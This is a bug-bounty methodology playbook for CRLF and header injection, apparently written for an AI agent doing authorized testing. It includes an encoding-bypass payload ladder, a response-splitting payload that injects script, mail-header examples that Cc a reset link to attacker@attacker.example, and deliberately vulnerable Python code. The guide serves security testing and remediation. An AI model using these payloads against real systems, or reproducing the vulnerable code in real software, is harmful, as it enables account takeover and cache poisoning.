---
class: header-injection
kind: bug-bounty-methodology
audience: ai-agent
family: injection
aliases: [CRLF injection, HTTP response splitting, HTTP header injection, response-header injection, SMTP header injection]
version: 1.0
source: "authored to vault conventions; rewritten, not imported, from aw-junaid/bug-bounty CRLF Injection methodology + CRLF Injection and header-injection cheatsheets (MIT; local clone accessed 2026-12-15); framework serializer behaviors verified against PHP/Django/Node.js documentation and source"
provenance: "upstream-only (owner-approved 2026-12-15): aw-junaid/bug-bounty (MIT) as the seed source; every CVE anchor re-checked against its primary advisory record at write time — IBM Lotus Domino CVE-2012-3301 (8.5.x, fixed 8.5.4), .NET CVE-2023-36049 / GHSA-c3hf-8vgx-72rh (fixed 6.0.25 / 7.0.14), Axios CVE-2026-40175 / GHSA-fvcv-3m26-pcqx (fixed 1.15.0 / 0.31.0), cpp-httplib CVE-2025-66570 / GHSA-xm2j-vfr9-mg9m (fixed 0.27.0), ewe CVE-2026-32881 / GHSA-9w88-79f8-m3vp (fixed 3.0.5), authentik CVE-2024-47070 / GHSA-7jxf-mmg9-9hg7 (fixed 2024.6.5 / 2024.8.3, gated on trusting client-supplied X-Forwarded-For); two wrong-class CVE cites from the source refused (CVE-2020-11022 = jQuery XSS, CVE-2019-7644 = Auth0 JWT signature leak); zero corpus evidence by design"
---

# Header Injection Methodology

Companion overview: [[header-injection]]. Tools are named in prose;
the tools vault owns their reference pages. Request-side CRLF that
desynchronizes front and back ends belongs to the [[request-smuggling]]
class; CRLF carried inside a URL the application fetches belongs to the
[[ssrf]] class's line-protocol delivery branch; this playbook owns the
generic CR/LF method and its response-side, mail-side, and log-side
consumers.

**Audience and rules:** an agent executing an authorized engagement.
Every probe is single-request and read-only. Canary values use hosts
you control or `example.com` forms — never a third party's live site.
Where a chain ends in content you control, demonstrate with a benign
marker (`X-Crlf-Canary`), never a real payload against real users.

**Goal invariant:** a CR or LF from your input changes the structure of
a message the target emits — a new header, a second response, an extra
mail recipient, or a forged log line. A marker that merely reflects
inside a header value is not the goal; it is a starting position.

## 1. The model in one page

The target writes a value you influence into a line-oriented message.
The line boundary is the CRLF delimiter; inject the delimiter and you
author the message structure after your value. Work it in order: find
the reflection, confirm the delimiter survives to the wire, map what
you can write, defeat the filter, then spend the *consumer* — browser,
cache, MTA, or log reader. The consumer, never the injection itself,
is the severity.

### Where the money is (triage priority)

1. Response splitting on a cacheable or shared response — stored
   script delivery through the cache ([[cache-attack]] owns the cache
   keying side; [[xss]] owns the payload craft).
2. `Set-Cookie` injection inside an authentication flow — the session
   fixation chain ([[csrf]] owns the forgery mechanics).
3. SMTP header injection in a password-reset or invitation flow —
   `Cc:`/`Bcc:` theft of a reset link, the account-takeover rung.
4. Single response-header injection on uncached pages — framing and
   attribute tricks; reportable but expect a Low.
5. Log forging — audit-trail integrity; chain value, rarely standalone.

### Triage intake — three answers that set the plan

1. **Which sink?** Response header, mail header, log line, or an
   upstream request the application forwards. The sink picks the
   escalation branch.
2. **Is the response shared?** Cache/CDN/proxy in front of the sink
   multiplies a split response from one visitor to every visitor.
3. **Who obeys the injected structure?** Browser, cache, MTA, or log
   pipeline — the answer is the impact statement in the report.

## Phase 0 — Find the reflection surface

### 0.1 Parameter lexicon

Flag these shapes in every parameter inventory (query, POST body,
JSON, cookies):

    redirect redirect_to redirect_url return return_to next goto
    url uri link dest destination target continue callback
    lang language locale country currency theme mode style
    file filename name path download attachment doc report

Redirect-shaped names share the surface with the open-redirect class —
test them for both classes in one pass. Locale/currency/theme names
are the classic `Set-Cookie` echo surfaces; filename-shaped names are
the `Content-Disposition` echo surfaces.

### 0.2 Reflected-header inventory

Values that appear in response *headers*, not bodies. Check, per
endpoint:

- `Location` on every `30x` — echo of a parameter?
- `Set-Cookie` values — echo of a preference parameter?
- `Content-Disposition` on downloads — echo of the requested/uploaded
  filename?
- Custom `X-` tracking headers that echo request data
  (`X-Forwarded-For` re-emitted, session identifiers, analytics IDs).

Grep proxy history for response headers containing values you
submitted — that is the candidate list.

### 0.3 Mail-header surfaces

Every feature that sends mail with a user-influenced field: password
reset (recipient), invitations (recipient and display name), share
notifications (recipient), contact forms (all fields). The SMTP
context turns the same CRLF into `Cc:`/`Bcc:`/subject lines.

### 0.4 Log surfaces

Custom analytics endpoints, audit logs that record request headers
(`User-Agent`, `X-Forwarded-For`, identifier headers), error handlers
that log the offending input. Log forging is confirmed by reading the
log output — if the target exposes any log view (admin panel, support
tool), it is the confirmation channel.

### 0.5 Adjacent surfaces (dispatch, do not duplicate)

- URL fetch parameters whose path reaches a line-oriented backend —
  [[ssrf]] playbook, its CRLF-delivery branch.
- HTTP/2 header values carrying newlines through a downgrade —
  [[request-smuggling]] playbook owns the desync mechanics.

## Phase 1 — Canary confirmation

Send one request with a canary header following the delimiter:

    GET /redirect?next=home%0d%0aX-Crlf-Canary:9f17 HTTP/1.1

Read the **raw bytes** of the response — this is the whole
confirmation step:

    curl -i --raw "https://target.example/redirect?next=home%0d%0aX-Crlf-Canary:9f17"

Decision table:

| Observation | Verdict | Next |
|---|---|---|
| Marker appears in a header value, no new header | Reflection only; serializer or filter won | Try the encoding ladder (Phase 3), then close |
| `X-Crlf-Canary` present as its own response header | Header injection confirmed | Phase 2 capability mapping |
| Two response frames in the byte stream | Response splitting confirmed | Phase 4 escalation — cache and proxy interplay |
| Connection desync / next request answers oddly | Splitting against a keep-alive front end | Stop; request-smuggling territory — switch playbooks |
| Nothing reflected at all | Dead surface | Close, or re-check with each ladder row once |

The distinction in row one is the class's core discipline: a marker
inside `Location` proves the value reached the header, not that a
delimiter survived. Node, Django, and PHP header setters reject CR/LF
before the socket — only the raw wire settles it.

## Phase 2 — Capability mapping

| Sink | Confirmed by | Impact ceiling |
|---|---|---|
| `Location` injection | Canary header beside the redirect | Open-redirect interplay; framing tricks |
| `Set-Cookie` injection | Injected cookie visible in response and browser | Session fixation chain ([[csrf]]) |
| Full response splitting | Two frames on the wire | Stored script on caches; cache poisoning ([[cache-attack]]) |
| SMTP header injection | Probe mail arrives at your own `Cc:` address | Reset-link theft → account takeover |
| Log injection | Forged lines in an exposed log view | Audit forgery; downstream parser chains |

Record per candidate: is the response cacheable, is the endpoint
pre-auth or post-auth, does a session identifier flow through the
value, and who reads the output.

## Phase 3 — Filter bypass classes

Run the ladder against every filter that rejected the plain
`%0d%0a`. Each row defeats a specific validation shape:

| Payload (appended to the reflected value) | Defeats |
|---|---|
| `%0aX-Crlf-Canary:1` | Filters blocking only the CR+LF pair; LF-tolerant servers |
| `%0dX-Crlf-Canary:2` | CR-only-tolerant servers (rare) |
| `%0D%0aX-Crlf-Canary:3` | Case-sensitive blocklists |
| `%250d%250aX-Crlf-Canary:4` | Decode-once-then-check ordering (double-encoded; the wire decodes twice) |
| `%25250aX-Crlf-Canary:5` | Double-decode gaps (a third decode exists downstream) |
| `%23%0d%0aX-Crlf-Canary:6` | Parsers that strip path junk at `#` before header use |
| `%3f%0d%0aX-Crlf-Canary:7` | Parsers that strip at `?` |
| `%2e%2e%2f%0d%0aX-Crlf-Canary:8` | Normalizers that keep the suffix after traversal stripping |
| `%2f%2e%2e%0d%0aX-Crlf-Canary:9` | Same, slash-leading form |
| `%u000d%u000aX-Crlf-Canary:10` | Legacy `%u` unicode-decoding filters (IIS-era) |
| `%%0a0aX-Crlf-Canary:11` | Malformed double-decoders |
| `X-Crlf-Canary:12%3b` (after a landed `%0d%0aSet-Cookie:`) | Cookie parsers that append attributes after `;` |

Confirm every landing at the wire with `curl --raw`; a normalizing
proxy between you and the sink can mask a split that downstream
consumers still parse. When a row lands in a mail field, replace the
header with `Cc: you@attacker.example` and your own inbox as the
confirmation channel — never a third party's address.

## Phase 4 — Escalation branches

### 4.1 Response splitting → script execution

The forged second response is the delivery vehicle:

    %0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0a
    Content-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a
    <script>marker()</script>

The `Content-Length: 0` ends the first response so the browser parses
only the forgery; the forged `Content-Type` and exact `Content-Length`
make the body parse. The payload itself is [[xss]] territory — this
class's finding is the split.

### 4.2 Set-Cookie injection → session fixation

Inject the application's own session cookie name with a value you
chose on a pre-auth response, then authenticate: if the session
survives login without rotation, the fixation holds. The forgery
chain (what the fixed cookie authorizes) is the [[csrf]] class's
mechanics; here the finding is cookie-writing capability.

### 4.3 Cache and proxy interplay

A split response stored by a shared cache serves your forged response
to every visitor of that URL. The cache-key discipline (unkeyed
inputs, `Vary` handling, web-cache poisoning method) is the
[[cache-attack]] class — escalate together, and never leave a poisoned
entry live in a shared cache: prove with a benign marker, then report
immediately.

### 4.4 SMTP header injection → reset-link theft

    {"email": "user@example.com\r\nCc: attacker@attacker.example"}

If the mail builder concatenates the address into the header block,
the reset link lands in your inbox. Impact is the reset link —
account takeover via a mailed secret. Use your own accounts for both
sides of the proof.

### 4.5 Log forging

Inject lines that mimic legitimate events — a fake successful admin
action, a fake client IP — and read them back through whatever log
view exists. Report the forgery capability; chained impact (a parser
or SIEM downstream) is a claim to evidence separately, not to assert.

### 4.6 Request-header shadowing (duplicate-precedence)

The same family with no CRLF needed: a client-supplied header whose
name collides with a server- or proxy-inserted one, where the
consumer reads the *first* occurrence. The verified anchors:

- cpp-httplib CVE-2025-66570 / GHSA-xm2j-vfr9-mg9m — client headers
  named `REMOTE_ADDR`/`REMOTE_PORT`/`LOCAL_ADDR`/`LOCAL_PORT` are
  parsed before the server inserts its own metadata with the same
  names, and `get_header_value` returns the first entry: spoofed
  connection metadata feeding IP-based authorization and logs. Fixed
  0.27.0; CNA CVSS 10.0 (NVD scored 9.8).
- ewe CVE-2026-32881 / GHSA-9w88-79f8-m3vp — chunked-transfer trailer
  fields merged into request headers after body parsing; the denylist
  blocks only nine names, so `authorization`, `cookie`, and
  `x-forwarded-for` are client-injectable and overwrite
  proxy-set values. Affected ≥0.6.0 <3.0.5, fixed 3.0.5.

### 4.7 Verified CVE anchors (version-matched targets are report-grade)

| CVE / GHSA | Product | Shape | Affected → Fix |
|---|---|---|---|
| CVE-2012-3301 | IBM Lotus Domino | HTTP-server CRLF → arbitrary headers, response splitting | 8.5.x → 8.5.4 |
| CVE-2023-36049 / GHSA-c3hf-8vgx-72rh | .NET | Untrusted URIs to `System.Net.WebRequest.Create` inject commands to backend FTP servers (elevation of privilege; CVSS 7.6) | 6.0 ≤6.0.24 → 6.0.25; 7.0 ≤7.0.13 → 7.0.14 |
| CVE-2026-40175 / GHSA-fvcv-3m26-pcqx | Axios | Prototype pollution elsewhere feeds unsanitized CRLF into merged header values — a request-splitting gadget, not a standalone bug; Node/Bun/Deno core HTTP rejects CRLF, so exploitation needs a custom adapter or non-Node runtime | ≥1.0.0 <1.15.0 → 1.15.0; <0.31.0 → 0.31.0 |
| CVE-2025-66570 / GHSA-xm2j-vfr9-mg9m | cpp-httplib | Header shadowing of server-inserted metadata (4.6) | <0.27.0 → 0.27.0 |
| CVE-2026-32881 / GHSA-9w88-79f8-m3vp | ewe | Trailer-field merge into request headers (4.6) | ≥0.6.0 <3.0.5 → 3.0.5 |
| CVE-2024-47070 / GHSA-7jxf-mmg9-9hg7 | authentik | Unparsable `X-Forwarded-For` value → policy exception → password stage skipped; gated: the instance must trust client-supplied XFF — not reproducible from external hosts on a properly configured deployment | <2024.6.5 and 2024.8.0-rc1–<2024.8.3 → 2024.6.5 / 2024.8.3 |

Boundary notes. **Host-header poisoning for link construction** (reset
links built from `Host`/`X-Forwarded-Host`, e.g. VigyBag
CVE-2024-46452, GHSA-3frr-hc3j-3mrr, an unreviewed community record)
is the [[open-redirect]] class's poisoning branch — same trust
failure, different mechanism, no CRLF required. **Ecosystem-anchored
CRLF bugs** stay in their technology units and are named, not
duplicated, here: Laravel's email-validation CRLF
(CVE-2026-48019, GHSA-5vg9-5847-vvmq) in the laravel unit, Log4j
layout CRLF (CVE-2026-34478, fixed 2.25.4) in the log4j unit,
`Content-Disposition` filename probes in the file-processing unit.

**Trap note — wrong-class CVE cites.** Two CVEs circulate in study
notes as "CRLF injection" that are not: CVE-2020-11022 (jQuery) is an
XSS in DOM-manipulation methods, and CVE-2019-7644 is an Auth0
WCF-service JWT signature leak in an error message. Neither is this
class; citing them as CRLF anchors is a report-credibility error.

## Phase 5 — Report and remediation

**Impact framing for the title:** title the chain, not the delimiter.
"Response splitting on cacheable `/search` delivers attacker script
to subsequent visitors" — not "CRLF injection in the q parameter".
"Injected `Cc:` header delivers password-reset link to attacker" —
not "newline in email field". The injected structure is the
mechanism; the consumer's behavior is the impact.

**Evidence pair:** the exact request (raw, with the encoded payload)
and the raw response bytes — for a split, captured with
`curl --raw` (or the proxy's raw view) so every CR/LF is visible;
`cat -A` style rendering in the report makes the delimiters
unambiguous. For mail: the received message's full headers. For logs:
the log excerpt with the forged lines. One request, one response, no
victim.

**Code pairs** — the surviving vulnerable shapes and the fix:

```python
# VULNERABLE — raw writer: http.server's send_header performs no
# CR/LF validation, so the delimiter passes verbatim to the socket
class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        nxt = urllib.parse.unquote(self.path.split("next=")[1])
        self.send_response(302)
        self.send_header("Location", nxt)   # %0d%0a lands on the wire
        self.end_headers()
```

```python
# VULNERABLE — mail construction: the address is concatenated into
# the header block; a newline becomes another recipient line
msg = ("From: noreply@target.example\r\n"
       f"To: {email}\r\n"                   # email = "a@b\r\nCc: attacker@attacker.example"
       "Subject: Reset\r\n\r\nYour link: ...")
```

```python
# SECURE — reject control characters where they are not allowed;
# never strip and continue
import re
if re.search(r"[\r\n]", value):
    abort(400)          # header value, mail field, or log key alike
# and prefer a validated serializer: Node core http, Django response
# headers, and PHP header() all refuse CR/LF for you
```

**Remediation notes:** reject values containing CR/LF at the point of
use — stripping is defeated by double-decode and alternate encodings.
Prefer framework header APIs over raw writers; where raw writing is
unavoidable (custom servers, proxies), validate immediately before
serialization. For mail, use a message-building library that encodes
header fields instead of string concatenation. A WAF rule blocking
CR/LF in arguments is defense-in-depth, not the fix — the decode
count is the bypass space. Do not accept "we sanitize on input" as a
fix without seeing the serializer: the last layer that checks the
value is the only one that matters.

## Falsifiable closeout claims

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An injected header appears on the wire | every ladder row leaves the value marker-only in the raw bytes |
| The response splits | the raw byte stream shows exactly one response frame |
| An injected cookie is honored | the browser's cookie jar shows only application-set cookies |
| The mail flow accepts an injected recipient | probe mail arrives with no extra recipient lines |
| The shared cache stores the forged variant | re-fetch after the probe returns the unpoisoned response (and report any entry that did persist) |

## Appendix — tooling in prose

- **CRLFuzz** (dwisiswant0) — fast scanner: give it a URL with a
  parameter marked `FUZZ` and it walks the common encodings, reporting
  which produce an injected header. Use against already-authorized,
  already-discovered candidates; it does not replace Phase 0.
- **CRLF Injection Scanner** (MichaelStott) — batch-mode checking of
  a URL list for reflected-then-injected parameters; useful at the
  end of Phase 0 to sweep the candidate inventory in one pass.
- **byp4xx** (lobuhi) — a 401/403 bypass ladder whose payload set
  includes CRLF-bearing header injections; second opinion on
  access-denied endpoints where a header sink is suspected.
- **Burp Suite** — Intruder with the Phase 3 ladder as the payload
  list, grep-match on the canary header name; Repeater for the raw
  byte inspection Phase 1 requires (response view in raw mode).
- **curl** — the confirmation instrument: `-i` to read headers,
  `--raw` to see the exact bytes, one request per candidate.
- **Injectus / crlf-injector** (BlackArch packaged; tools vault pages
  exist) — additional open-source CRLF fuzzers for bulk sweeps.

All automation against authorized scope only; the manual raw-byte
canary (Phase 1) remains the reportable evidence.
